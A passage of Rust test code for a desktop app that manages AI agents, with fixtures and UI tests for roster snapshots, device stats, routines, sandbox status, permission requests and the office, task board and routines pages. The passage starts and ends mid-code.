        shared.set(runs_value(target.as_ref().map(|(_, r)| r.as_str()), if target.is_some() { "loading" } else { "idle" }, &[], None));
        if let Some(rpc) = engine::get().current() {
            follow_runs(&follow, &shared, &rpc);
        }
    });
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    #[path = "cloud_agents.rs"]
    mod cloud_agents;
    #[path = "cloud_policy.rs"]
    mod cloud_policy;
    #[path = "consent.rs"]
    mod consent;
    #[path = "office.rs"]
    mod office;
    #[path = "routine_runs.rs"]
    mod routine_runs;
    #[path = "sidebar_switch.rs"]
    mod sidebar_switch;

    #[test]
    fn an_interrupted_watch_keeps_the_roster_until_a_complete_snapshot_including_a_delete() {
        let roster = Roster::default();
        let full = json!({"agents":[{"id":"a","name":"Ada","mainChatId":"main"}],"groups":[{"id":"g"}]});
        assert!(roster.heard(full.clone()));
        for bad in [
            Json::Null, json!({}), json!([]), json!({"agents":null}),
            json!({"agents":[],"state":"loading"}), json!({"agents":[],"error":"offline"}),
            json!({"agents":[{}]}), json!({"agents":[],"groups":{}}),
        ] {
            assert!(!roster.heard(bad));
            assert_eq!(*roster.now.borrow(), full);
        }
        assert!(roster.heard(json!({"agents":[],"groups":[]})));
        assert_eq!(shown(&roster.now.borrow()), json!({"state":"ready","agents":[],"groups":[]}));
    }

    #[test]
    fn the_pages_see_loading_until_the_engine_has_said_who_there_is() {
        assert_eq!(shown(&Json::Null), json!({ "state": "loading", "agents": [], "groups": [] }));
        let heard = json!({ "agents": [{ "id": "a", "name": "Ada" }], "groups": [] });
        assert_eq!(shown(&heard), json!({ "state": "ready", "agents": [{ "id": "a", "name": "Ada" }], "groups": [] }));
        // An older engine names no groups.
        assert_eq!(shown(&json!({ "agents": [] }))["groups"], json!([]));
    }

    #[test]
    fn an_empty_list_a_page_sends_is_a_list_whatever_shape_it_came_in() {
        let none = lists(json!({ "name": "Mail", "allowedIntegrations": {} }), &AGENT_LISTS);
        assert_eq!(none, json!({ "name": "Mail", "allowedIntegrations": [] }));
        let some = lists(json!({ "allowedIntegrations": ["outlook"] }), &AGENT_LISTS);
        assert_eq!(some["allowedIntegrations"], json!(["outlook"]));
        assert_eq!(lists(json!({ "name": "Mail" }), &AGENT_LISTS), json!({ "name": "Mail" }));
    }

    #[test]
    fn a_device_is_read_by_its_memory_its_home_disk_and_its_cores() {
        let said = json!({
            "memory": { "totalBytes": 34_359_738_368_u64, "availableBytes": 8_589_934_592_u64 },
            "storage": {
                "wavexData": { "totalBytes": 1_u64, "availableBytes": 1_u64 },
                "home": { "totalBytes": 1_000_000_000_000_u64, "availableBytes": 250_000_000_000_u64 },
            },
            "cpu": { "model": "M3", "logicalCores": 12 },
        });
        assert_eq!(
            stats_shown(&said),
            json!({ "memoryTotal": 34_359_738_368_u64, "memoryFree": 8_589_934_592_u64,
                "diskTotal": 1_000_000_000_000_u64, "diskFree": 250_000_000_000_u64, "cores": 12 })
        );
        // No home disk: Wavex's own. What a device didn't say isn't made up.
        let bare = json!({ "memory": { "totalBytes": 8, "availableBytes": null }, "storage": { "wavexData": { "availableBytes": 5 } } });
        assert_eq!(stats_shown(&bare), json!({ "memoryTotal": 8, "diskFree": 5 }));
        assert_eq!(stats_shown(&Json::Null), json!({}));
    }

    #[test]
    fn a_page_takes_the_limit_on_servers_away_by_saying_all() {
        let every = unlimited(json!({ "allowedServers": "all", "allowedIntegrations": "all" }), &AGENT_UNLIMITED);
        assert_eq!(every, json!({ "allowedServers": null, "allowedIntegrations": "all" }), "only servers have no limit to return to");
        let named = unlimited(lists(json!({ "allowedServers": {} }), &AGENT_LISTS), &AGENT_UNLIMITED);
        assert_eq!(named, json!({ "allowedServers": [] }), "none named is none, not every one");
        assert_eq!(unlimited(json!({ "allowedServers": ["linear"] }), &AGENT_UNLIMITED)["allowedServers"], json!(["linear"]));
    }

    #[test]
    fn an_empty_text_clears_a_field_that_can_be_cleared_and_no_other() {
        let patch = patch_of(json!({ "name": "", "role": " ", "groupId": "", "instructions": "" }), &AGENT_CLEARED);
        assert_eq!(patch, json!({ "name": "", "role": null, "groupId": null, "instructions": "" }));
        assert_eq!(patch_of(Json::Null, &AGENT_CLEARED), json!({}));
        assert_eq!(patch_of(json!({ "hue": "" }), &GROUP_CLEARED), json!({ "hue": null }));
    }

    #[test]
    fn a_routines_moments_are_seconds_on_the_page_and_moments_again_for_the_engine() {
        let kept = json!({
            "id": "r1", "agentId": "ada", "title": "Brief", "prompt": "Sum up.", "target": "main", "enabled": true,
            "schedule": { "kind": "at", "at": "2026-03-02T08:00:00Z" },
            "nextRunAt": "2026-03-02T08:00:00Z", "createdAt": "2026-03-01T08:00:00Z",
        });
        let shown = routines_shown(Some("ada"), Some(&json!([kept])), None);
        assert_eq!((shown["state"].as_str(), shown["agent"].as_str()), (Some("ready"), Some("ada")));
        let routine = &shown["routines"][0];
        assert_eq!((routine["next"].as_i64(), routine["last"].is_null()), (Some(1_772_438_400), true));
        assert_eq!(routine["schedule"]["at"], json!(1_772_438_400));

        // Nothing open, nothing heard yet, and a device that can't be asked.
        assert_eq!(routines_shown(None, None, None)["state"], "idle");
        assert_eq!(routines_shown(Some("ada"), None, None)["state"], "loading");
        let failed = routines_shown(Some("ada"), None, Some("offline"));
        assert_eq!((failed["state"].as_str(), failed["error"].as_str()), (Some("failed"), Some("offline")));

        // What a page sends back carries only what a routine is asked as.
        let asked = routine_asked(routine.clone()).unwrap();
        assert_eq!(asked["schedule"], json!({ "kind": "at", "at": "2026-03-02T08:00:00+00:00" }));
        assert!(asked.get("next").is_none() && asked.get("nextRunAt").is_none() && asked.get("createdAt").is_none());
        let every = json!({ "agentId": "ada", "schedule": { "kind": "every", "minutes": 60 } });
        assert_eq!(routine_asked(every.clone()).unwrap(), every);
        assert!(routine_asked(json!({ "schedule": { "kind": "at" } })).is_err());
    }

    #[test]
    fn the_pages_read_this_computers_sandboxes_and_why_it_runs_none() {
        assert_eq!(sandboxes_shown(&Json::Null), json!({ "known": false, "unavailable": null, "sandboxes": [] }));
        let kept = json!({ "unavailable": "Turn on virtualization", "sandboxes": [{ "deviceId": "sbx-1", "agentId": "a", "state": "failed" }] });
        let shown = sandboxes_shown(&kept);
        assert_eq!(shown["known"], true);
        assert_eq!(shown["unavailable"], "Turn on virtualization");
        assert_eq!(shown["sandboxes"][0]["deviceId"], "sbx-1");
    }

    #[test]
    fn an_agent_in_a_sandbox_shows_how_its_machine_stands_and_lets_the_person_act_on_it() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.boxed");
        app.host.run_command("agents_page.use_office");
        app.host.run_command("agents_page.open");
        app.frames(30);
        // An agent that runs on the computer itself has no such row.
        go(&app, "/agent/ada/profile");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert!(app.find("#agent-machine").is_none(), "{}", app.tree());
        go(&app, "/office");
        app.frames(30);

        app.click("role:button \"Boxed, Idle\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        for words in ["Its Box couldn't be started", "Couldn't reach Wavex's servers"] {
            assert!(texts.iter().any(|t| t == words), "missing {words}: {texts:?}");
        }
        app.click("#agent-machine >> role:button \"Try again\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("roster.sandbox_action".to_owned(), json!({ "device": "sbx-1", "action": "retry" })))
        );

        // A running one is stopped from here; one this computer can't make says why and offers nothing.
        app.host.run_command("agents_page.boxed_running");
        app.frames(30);
        assert!(has(&mut app, "Its Box is running"), "{:?}", app.texts());
        app.click("#agent-machine >> role:button \"Stop\"");
        app.frames(20);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("roster.sandbox_action".to_owned(), json!({ "device": "sbx-2", "action": "stop" })))
        );
        app.host.run_command("agents_page.boxed_unavailable");
        app.frames(30);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        assert!(texts.iter().any(|t| t == "It has no Box yet"), "{texts:?}");
        assert!(texts.iter().any(|t| t.contains("Turn on virtualization")), "{texts:?}");
        assert!(app.find("#agent-machine >> role:button").is_none(), "{}", app.tree());
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn a_request_is_shown_by_its_kind_with_its_moment_in_seconds() {
        let kept = json!({ "requests": [
            {
                "id": "q1", "change": { "kind": "create", "patch": { "name": "Inbox" } }, "agentName": "Inbox",
                "lines": [{ "field": "name", "value": "Inbox" }], "byAgentId": "ada", "status": "pending",
                "at": 1_772_438_400_500_i64,
            },
            { "id": "q2", "change": { "kind": "archive", "agentId": "old" }, "agentName": "Retired", "status": "declined", "at": 0 },
        ] });
        let shown = requests_shown(&kept);
        let first = &shown["requests"][0];
        assert_eq!((first["kind"].as_str(), first["at"].as_i64()), (Some("create"), Some(1_772_438_400)));
        assert_eq!(first["lines"], json!([{ "field": "name", "value": "Inbox" }]));
        assert!(first.get("change").is_none(), "the pages read what was asked from its lines");
        assert!(first["targetId"].is_null(), "a new agent is no one yet");
        assert_eq!((shown["requests"][1]["kind"].as_str(), shown["requests"][1]["targetId"].as_str()), (Some("archive"), Some("old")));
        // Nothing heard yet, or an engine that keeps none.
        assert_eq!(requests_shown(&Json::Null), json!({ "requests": [] }));
    }

    #[test]
    fn a_request_of_a_kind_this_app_does_not_know_is_passed_on_and_keeps_the_others() {
        let kept = json!({ "requests": [
            { "id": "q1", "change": { "kind": "allowApp", "agentId": "scout", "app": { "name": "Files" } }, "agentName": "Scout", "status": "pending", "at": 1000 },
            { "id": "q2", "change": "a shape from later", "agentName": "Ada", "status": "pending" },
            { "id": "q3", "change": { "kind": "archive", "agentId": "old" }, "agentName": "Retired", "status": "pending", "at": 2000 },
        ] });
        let shown = requests_shown(&kept);
        let ids: Vec<_> = shown["requests"].as_array().unwrap().iter().map(|r| r["id"].as_str()).collect();
        assert_eq!(ids, vec![Some("q1"), Some("q2"), Some("q3")], "{shown}");
        assert_eq!((shown["requests"][0]["kind"].as_str(), shown["requests"][0]["targetId"].as_str()), (Some("allowApp"), Some("scout")));
        assert!(shown["requests"][1]["kind"].is_null(), "no kind is no known kind: {shown}");
        assert_eq!(shown["requests"][2]["kind"].as_str(), Some("archive"));
    }

    #[test]
    fn a_request_for_one_more_integration_or_server_names_it_by_its_id() {
        let kept = json!({ "requests": [
            { "id": "q1", "change": { "kind": "allowIntegration", "agentId": "scout", "integration": "gmail" }, "agentName": "Scout", "status": "pending" },
            { "id": "q2", "change": { "kind": "allowMcpServer", "agentId": "scout", "serverId": "context7" }, "agentName": "Scout", "status": "pending" },
            { "id": "q3", "change": { "kind": "delete", "agentId": "old" }, "agentName": "Retired", "status": "pending" },
        ] });
        let shown = requests_shown(&kept);
        let reach: Vec<_> = shown["requests"].as_array().unwrap().iter().map(|r| r.get("reach").and_then(Json::as_str)).collect();
        assert_eq!(reach, vec![Some("gmail"), Some("context7"), None], "{shown}");
        assert_eq!((shown["requests"][2]["kind"].as_str(), shown["requests"][2]["targetId"].as_str()), (Some("delete"), Some("old")));
    }

    thread_local! {
        /// The servers the pages' account keeps, in the test that is running.
        static SERVERS: RefCell<Json> = RefCell::new(json!([]));
        /// Where the pages' `ui.persist` saves in the test that is running:
        /// nowhere but in memory, unless a test starts the app again.
        pub(crate) static STORAGE: RefCell<Option<std::path::PathBuf>> = const { RefCell::new(None) };
    }

    /// The shell on the agents fixture, with every change a page asks for
    /// kept in `asked`.
    fn pages(asked: Rc<RefCell<Vec<(String, Json)>>>) -> zgx_script::testing::TestApp {
        pages_with(asked, json!({ "available": false, "apps": [] }))
    }

    /// Outlook connected and SharePoint not, as the engine lists them.
    fn two_apps() -> Json {
        json!({ "available": true, "apps": [
            { "id": "outlook", "name": "Outlook", "connection": { "id": "ca_1", "state": "connected" } },
            { "id": "sharepoint", "name": "SharePoint" },
        ] })
    }

    /// The same, with `listed` as what the engine says of integrations.
    fn pages_with(asked: Rc<RefCell<Vec<(String, Json)>>>, listed: Json) -> zgx_script::testing::TestApp {
        pages_made(asked, listed, false)
    }

    /// The pages in a window with file dialogs, which a test answers through the app's `desktop`.
    fn pages_in_a_window(asked: Rc<RefCell<Vec<(String, Json)>>>) -> zgx_script::testing::TestApp {
        pages_made(asked, json!({ "available": false, "apps": [] }), true)
    }

    fn pages_made(asked: Rc<RefCell<Vec<(String, Json)>>>, listed: Json, window: bool) -> zgx_script::testing::TestApp {
        pages_at("ui/agents_page_fixture.luau", asked, listed, window, |_, _| {})
    }

    /// The agents pages from `fixture` (this one's, or one built on it), with whatever else `wire` answers: the team's pages are tested on the same ground (team/tests.rs).
    pub(crate) fn pages_at(
        fixture: &'static str,
        asked: Rc<RefCell<Vec<(String, Json)>>>,
        listed: Json,
        window: bool,
        wire: impl Fn(&ScriptHost, &Rc<RefCell<Vec<(String, Json)>>>) + 'static,
    ) -> zgx_script::testing::TestApp {
        use zgx_script::testing::TestApp;

        let path = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR")).join(fixture);
        let storage = STORAGE.with(|kept| kept.borrow().clone());
        let made = move |runtime: &zgx::reactive::Runtime| {
            let host = ScriptHost::new(runtime, path.clone());
            let host = match &storage {
                Some(dir) => host.storage(dir.clone()),
                None => host,
            };
            let host = crate::plugins::lend_design_system(host, &path);
            host.shared("zgx.window.size", zgx_script::window_size_value(1400., 1000.));
            for (name, reply) in [
                ("roster.save", json!({ "id": "nova" })),
                ("roster.set_archived", Json::Null),
                ("roster.delete", Json::Null),
                ("roster.save_group", json!("g-new")),
                ("roster.delete_group", Json::Null),
                ("roster.create_task", json!("t-new")),
                ("roster.set_task", Json::Null),
                ("roster.put_away", Json::Null),
                ("sessions.set_device_placement", Json::Null),
                ("roster.sandbox_action", json!({ "deviceId": "sbx-1", "state": "running" })),
                (
                    "roster.device_stats",
                    json!({ "memoryTotal": 34_359_738_368_u64, "memoryFree": 8_589_934_592_u64, "diskFree": 268_435_456_000_u64, "cores": 12 }),
                ),
                ("roster.save_routine", json!({})),
                ("roster.delete_routine", Json::Null),
                ("roster.run_routine", Json::Null),
                ("roster.answer_request", json!({ "id": "q-new", "status": "approved" })),
                ("integrations.answer", json!({ "id": "w-mail", "status": "approved" })),
                ("integrations.connect", json!("https://connect.test/sharepoint")),
                ("integrations.disconnect", Json::Null),
            ] {
                let asked = asked.clone();
                host.async_action(name, move |args| {
                    asked.borrow_mut().push((name.to_owned(), value_json(&args)));
                    let reply = json_value(&reply);
                    async move { Ok(reply) }
                });
            }
            // The page tests exercise the explicit second click. The consent
            // tests replace both actions with the real Rust review bridge.
            host.async_action("roster.review_request", |args| {
                let args = value_json(&args);
                let mut row = args["row"].clone();
                if row["kind"] == "allowApp" {
                    row["kind"] = Json::Null;
                    row["lines"] = json!([]);
                }
                let card = json_value(&json!({
                    "id":args["id"], "kind":args["kind"], "row":row, "canApprove":true, "token":args["id"],
                }));
                async move { Ok(card) }
            });
            host.action("roster.dismiss_review", |_| {});
            // Another computer's sandboxes: the other computer keeps one, stopped, and nothing else answers.
            let elsewhere = asked.clone();
            host.async_action("roster.sandboxes_on", move |args| {
                let args = value_json(&args);
                let reply = match args["device"].as_str() {
                    Some("box") => Ok(json_value(&json!({ "known": true, "sandboxes": [{ "deviceId": "sbx-9", "agentId": "far", "state": "stopped" }] }))),
                    _ => Err("offline".to_owned()),
                };
                elsewhere.borrow_mut().push(("roster.sandboxes_on".to_owned(), args));
                async move { reply }
            });
            // The account's servers, as the edge keeps them: one added or
            // removed is in or out of what is listed next.
            host.async_action("roster.servers", |_| {
                let reply = json_value(&SERVERS.with(|kept| kept.borrow().clone()));
                async move { Ok(reply) }
            });
            let adds = asked.clone();
            host.async_action("roster.add_server", move |args| {
                let args = value_json(&args);
                adds.borrow_mut().push(("roster.add_server".to_owned(), args.clone()));
                let reply = match args["name"].as_str() {
                    Some("one too many") => Err("You have 16 servers already. Remove one first.".to_owned()),
                    name => {
                        let mut server = json!({ "deviceId": "srv-new", "enrolled": false, "created": 3 });
                        if let Some(name) = name {
                            server["name"] = json!(name);
                        }
                        SERVERS.with(|kept| kept.borrow_mut().as_array_mut().expect("a list").push(server.clone()));
                        server["code"] = json!("ABCD-EFGH");
                        server["expires"] = json!(chrono::Utc::now().timestamp() + 600);
                        Ok(json_value(&server))
                    }
                };
                async move { reply }
            });
            let removes = asked.clone();
            host.async_action("roster.remove_server", move |args| {
                let args = value_json(&args);
                SERVERS.with(|kept| kept.borrow_mut().as_array_mut().expect("a list").retain(|s| s["deviceId"] != args["device"]));
                removes.borrow_mut().push(("roster.remove_server".to_owned(), args));
                async move { Ok(Value::Nil) }
            });
            let listed = listed.clone();
            host.async_action("integrations.list", move |_| {
                let reply = json_value(&listed);
                async move { Ok(reply) }
            });
            let opened = asked.clone();
            host.action("open_url", move |args| {
                opened.borrow_mut().push(("open_url".to_owned(), value_json(&args)));
            });
            let watched = asked.clone();
            host.action("roster.watch_routines", move |args| {
                watched.borrow_mut().push(("roster.watch_routines".to_owned(), value_json(&args)));
            });
            wire(&host, &asked);
            host
        };
        let mut app = if window { TestApp::with_desktop(made) } else { TestApp::new(made) };
        assert_eq!(app.error(), None);
        app.ui.scene.borrow_mut().resize(1400., 1000.);
        app.frames(20);
        app
    }

    /// Goes where the sidebar, the office or the palette would take the person: `/office`, `/office/needs`, `/tasks`, `/devices`, `/agent/<id>/<tab>`.
    pub(super) fn go(app: &zgx_script::testing::TestApp, path: &str) {
        assert!(app.host.open_route(path), "no route to {path}");
        app.frames(30);
    }

    /// What the scripts were warned about in the agents pages' own files.
    fn warned(app: &zgx_script::testing::TestApp) -> Vec<String> {
        const OWN: [&str; 16] = [
            "private_cloud.luau",
            "groups.luau",
            "rank.luau",
            "devices.luau",
            "stage.luau",
            "board.luau",
            "inbox.luau",
            "parts.luau",
            "editor.luau",
            "model.luau",
            "roster.luau",
            "routines.luau",
            "requests.luau",
            "machine.luau",
            "writes.luau",
            "integrations.luau",
        ];
        app.host
            .warnings()
            .into_iter()
            .filter(|w| w.contains("design lint") || w.contains("agents/") || OWN.iter().any(|file| w.contains(file)))
            .collect()
    }

    fn has(app: &mut zgx_script::testing::TestApp, text: &str) -> bool {
        app.texts().iter().any(|t| t == text)
    }

    /// Scrolls the open dialog until `target` is inside what it shows, as the person does before pressing it: a press lands where the target is, seen or not.
    fn reach(app: &mut zgx_script::testing::TestApp, target: &str) {
        let mut step = 1.;
        for _ in 0..16 {
            let (at, dialog) = (app.bounds(target), app.bounds("role:dialog"));
            let foot = app.bounds("role:dialog >> role:button \"Cancel\"").y;
            let (over, under) = (at.y + at.height + 16. - foot, dialog.y + 72. - at.y);
            let by = if over > 0. { over } else if under > 0. { -under } else { return };
            app.scroll("role:dialog", by * step);
            app.frames(4);
            // Which way a wheel turns the page is the system's to say: one that took it further away is turned around.
            let now = app.bounds(target).y;
            if (by > 0.) == (now > at.y) && now != at.y {
                step = -step;
            }
        }
        panic!("{target} can't be brought into the dialog: {}", app.tree());
    }

    /// Presses something in the editor wherever it is in it.
    fn press(app: &mut zgx_script::testing::TestApp, target: &str) {
        reach(app, target);
        app.click(target);
    }

    /// Unfolds what the editor keeps folded away: its group, its model, what the agent may do and reach, its voice, and its template file.
    fn more(app: &mut zgx_script::testing::TestApp) {
        press(app, "#agent-edit >> role:button \"More options\"");
        app.frames(10);
    }

    /// The computers whose models the pages asked to be shown, in order, as the fixture kept them.
    fn looked(app: &zgx_script::testing::TestApp) -> Vec<String> {
        app.host
            .states()
            .into_iter()
            .find(|(name, _)| name.ends_with("agents_page_looked"))
            .map(|(_, list)| list.list().iter().map(crate::auth::text).collect())
            .unwrap_or_default()
    }

    /// What the page last asked to be saved of an agent.
    fn last_save(asked: &Rc<RefCell<Vec<(String, Json)>>>) -> Json {
        let asked = asked.borrow();
        asked.iter().rev().find(|(name, _)| name == "roster.save").map(|(_, args)| args.clone()).expect("a save")
    }

    /// Everything the page asked under `name`, in order.
    fn all(asked: &Rc<RefCell<Vec<(String, Json)>>>, name: &str) -> Vec<Json> {
        asked.borrow().iter().filter(|(said, _)| said == name).map(|(_, args)| args.clone()).collect()
    }

    /// The editor on a new agent called `name`.
    fn making(app: &mut zgx_script::testing::TestApp, name: &str) {
        app.host.run_command("agents_page.open");
        assert!(app.wait_until(|app| app.find("role:button \"New agent\"").is_some()), "{}", app.tree());
        app.frames(20);
        app.click("role:button \"New agent\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        app.fill("role:textbox \"Name\"", name);
    }

    /// Picks the `nth` choice of the select called `label` inside `within`.
    fn choose_in(app: &mut zgx_script::testing::TestApp, within: &str, label: &str, nth: usize) {
        app.click(&format!("{within} >> role:button \"{label}\""));
        app.frames(20);
        // A long menu opens scrolled to its current choice. A click on a
        // clipped row would hit the dialog behind the menu.
        let menu = format!("role:menu \"{label}\"");
        let target = format!("{menu} >> #select-option-{nth}");
        let mut step = 1.;
        for _ in 0..8 {
            let (at, view) = (app.bounds(&target), app.bounds(&menu));
            if at.y >= view.y && at.y + at.height <= view.y + view.height {
                break;
            }
            let by = at.y + at.height / 2. - view.y - view.height / 2.;
            app.scroll(&menu, by * step);
            app.frames(10);
            let now = app.bounds(&target).y;
            if now == at.y || (by > 0.) == (now > at.y) {
                step = -step;
            }
        }
        let (at, view) = (app.bounds(&target), app.bounds(&menu));
        assert!(at.y >= view.y && at.y + at.height <= view.y + view.height, "{at:?} outside {view:?}");
        app.click(&target);
        app.frames(20);
    }

    /// Picks the `nth` choice of the editor's select called `label`.
    fn choose(app: &mut zgx_script::testing::TestApp, label: &str, nth: usize) {
        press(app, &format!("#agent-edit >> role:button \"{label}\""));
        app.frames(20);
        app.click(&format!("#select-option-{nth}"));
        app.frames(20);
    }

    /// Presses the row called `label` in the agent page's menu.
    fn menu_row(app: &mut zgx_script::testing::TestApp, label: &str) {
        let row = [format!("role:menuitem \"{label}\""), format!("role:menu >> role:button \"{label}\""), format!("role:menu >> \"{label}\"")]
            .into_iter()
            .find(|row| app.find(row).is_some())
            .unwrap_or_else(|| panic!("no {label} in the menu: {}", app.tree()));
        app.click(&row);
    }

    /// Gives the keyboard to `row` without pressing it.
    fn focus(app: &mut zgx_script::testing::TestApp, row: &str) {
        let target = app.target(row).unwrap_or_else(|e| panic!("{row}: {e:?}"));
        assert!(app.ui.input.focus(&app.ui.scene, Some(target)) || app.ui.input.focused() == Some(target), "{row} takes the keyboard: {}", app.tree());
        app.frames(4);
    }

    #[test]
    fn the_office_seats_everyone_in_use_and_says_how_each_is_doing() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.none");
        app.host.run_command("agents_page.use_office");
        app.host.run_command("agents_page.open");
        app.frames(30);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        assert!(has(&mut app, "No agents yet") && has(&mut app, "Create an agent"), "{texts:?}");

        app.host.run_command("agents_page.team");
        app.frames(30);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        for words in ["Core team", "No group", "Ada", "Scout", "Otto", "Chief of staff", "Overview", "Tasks", "Devices", "Needs you"] {
            assert!(texts.iter().any(|t| t == words), "missing {words}: {texts:?}");
        }
        assert!(!texts.iter().any(|t| t == "Retired"), "an archived agent has no desk: {texts:?}");
        // Scout is stopped on the person and Otto's task failed: each seat says so.
        assert!(app.find("role:button \"Scout, Needs you\"").is_some(), "{}", app.tree());
        assert!(app.find("role:button \"Otto, Something went wrong\"").is_some(), "{}", app.tree());
        assert!(app.find("role:button \"Ada, Idle\"").is_some(), "{}", app.tree());

        // A seat opens its agent's main chat under its head; its tasks are a tab of its own, with no one else's, and what it is told is its profile.
        app.click("role:button \"Scout, Needs you\"");
        app.frames(30);
        assert_eq!(app.error(), None);
        assert!(app.find("#agent-head").is_some(), "{}", app.tree());
        for tab in ["Chat", "Tasks", "Routines", "Profile"] {
            assert!(app.find(&format!("#agent-head >> role:tab \"{tab}\"")).is_some(), "missing {tab}: {}", app.tree());
        }
        go(&app, "/agent/scout/tasks");
        assert_eq!(app.error(), None);
        let texts = app.texts();
        for words in ["New task", "Read the Q3 report", "Draft the summary"] {
            assert!(texts.iter().any(|t| t == words), "missing {words}: {texts:?}");
        }
        assert!(app.find("#agent-page >> \"Cut the release\"").is_none(), "another agent's task: {texts:?}");
        go(&app, "/agent/scout/profile");
        assert!(has(&mut app, "Instructions") && has(&mut app, "No instructions yet."), "{:?}", app.texts());

        app.click("role:button \"New task\"");
        app.frames(20);
        assert!(has(&mut app, "New task for Scout"), "{:?}", app.texts());
        app.click("role:button \"Create task\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(asked.borrow().last().map(|(name, args)| (name.as_str(), args["agent"].clone())), Some(("roster.create_task", json!("scout"))));
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn the_board_puts_each_task_where_its_chat_is_and_the_inbox_lists_what_needs_the_person() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        app.host.run_command("agents_page.open");
        app.frames(30);
        go(&app, "/tasks");
        app.frames(30);
        assert_eq!(app.error(), None);
        for (lane, task) in [
            ("todo", "Draft the summary"),
            ("waiting", "Read the Q3 report"),
            ("blocked", "Cut the release"),
            ("done", "Tag the build"),
        ] {
            assert!(app.find(&format!("#agents-lane-{lane} >> \"{task}\"")).is_some(), "{task} isn't in {lane}:\n{}", app.tree());
        }
        // A main chat is no task.
        assert!(app.find("#agents-board >> \"Otto\"").is_none(), "{}", app.tree());

        // Dragging a task to another lane puts it there by hand: on the lane itself, with no place among its cards.
        app.drag("#agents-lane-todo >> \"Draft the summary\"", "#agents-lane-done >> \"Done\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("roster.set_task".to_owned(), json!({ "chat": "t-summary", "lane": "done" })))
        );

        go(&app, "/office/needs");
        app.frames(30);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        assert!(texts.iter().any(|t| t == "Read the Q3 report") && texts.iter().any(|t| t == "Cut the release"), "{texts:?}");
        assert!(app.find("#agents-inbox >> \"Read the Q3 report\"").is_some(), "{texts:?}");
        assert!(app.find("#agents-inbox >> \"Draft the summary\"").is_none(), "nothing to do about a task not begun: {texts:?}");
        assert_eq!(warned(&app), Vec::<String>::new());
    }

    #[test]
    fn an_agents_routines_are_listed_run_paused_made_and_deleted_from_its_page() {
        let asked = Rc::new(RefCell::new(Vec::new()));
        let mut app = pages(asked.clone());
        app.host.run_command("agents_page.team");
        go(&app, "/agent/scout/routines");
        assert_eq!(app.error(), None);
        // The page asks for this agent's routines, and waits for them.
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("roster.watch_routines".to_owned(), json!({ "agent": "scout" })))
        );
        assert!(app.find("#agent-routines-list").is_none(), "{}", app.tree());

        app.host.run_command("agents_page.routines");
        app.frames(30);
        assert_eq!(app.error(), None);
        let texts = app.texts();
        // One line each: its name, how often, and how it stands only where that isn't as usual.
        for words in ["Morning brief", "Mon, Wed at 09:00", "Inbox sweep", "Every 2 hours", "Paused", "Year-end report", "Once", "Couldn't run"] {
            assert!(texts.iter().any(|t| t == words), "missing {words}: {texts:?}");
        }
        assert!(texts.iter().any(|t| t.starts_with("in ")), "{texts:?}");

        // Fired by hand from its "⋯" (shown on hover and focus), and paused from there.
        app.hover("#agent-routines-list >> .agent-routine[2]");
        app.frames(5);
        app.click("#agent-routines-list >> .agent-routine[2] >> role:button \"More\"");
        app.frames(10);
        app.click("role:menu >> role:button \"Run now\"");
        app.frames(20);
        assert_eq!(
            asked.borrow().last().cloned(),
            Some(("roster.run_routine".to_owned(), json!({ "agent": "scout", "id": "r-sweep" })))
        );
        app.hover("#agent-routines-list >> .agent-routine[1]");
        app.frames(5);
        app.click("#agent-routines-list >> .agent-routine[1] >> role:button \"More\"");
        app.frames(10);
        app.click("role:menu >> role:button \"Pause\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!(name, "roster.save_routine");
            assert_eq!((args["routine"]["id"].as_str(), args["routine"]["enabled"].as_bool()), (Some("r-brief"), Some(false)), "{args}");
        }

        // A new one needs a title and what to do, and is asked for as set.
        app.click("role:button \"New routine\"");
        app.frames(20);
        let before = asked.borrow().len();
        app.click("role:button \"Create routine\"");
        app.frames(10);
        assert!(has(&mut app, "Give it a title") && has(&mut app, "Say what it should do"), "{:?}", app.texts());
        assert_eq!(asked.borrow().len(), before);
        app.fill("role:textbox \"Title\"", "Standup notes");
        app.fill("role:textbox \"What should it do?\"", "Write up what changed since yesterday.");
        app.fill("role:textbox \"Time\"", "7:30");
        app.click("role:checkbox \"Mon\"");
        app.frames(10);
        app.click("role:button \"Create routine\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        {
            let asked = asked.borrow();
            let (name, args) = asked.last().expect("a save");
            assert_eq!(name, "roster.save_routine");
            assert_eq!(
                args["routine"],
                json!({
                    "agentId": "scout", "title": "Standup notes", "prompt": "Write up what changed since yesterday.",
                    "schedule": { "kind": "daily", "hour": 7, "minute": 30, "weekdays": [1] },
                    "target": "main", "enabled": true,
                })
            );
        }

        // Deleting asks first.
        app.hover("#agent-routines-list >> .agent-routine[1]");
        app.frames(5);
        app.click("#agent-routines-list >> .agent-routine[1] >> role:button \"More\"");
        app.frames(10);
        app.click("role:menu >> role:button \"Delete\"");
        app.frames(20);
        assert!(app.texts().iter().any(|t| t.contains("Morning brief") && t.starts_with("Delete")), "{:?}", app.texts());
        app.click("role:dialog >> role:button \"Delete\"");
        app.frames(20);
        assert_eq!(app.error(), None);
        assert_eq!(
            asked.borrow().last().cloned(),
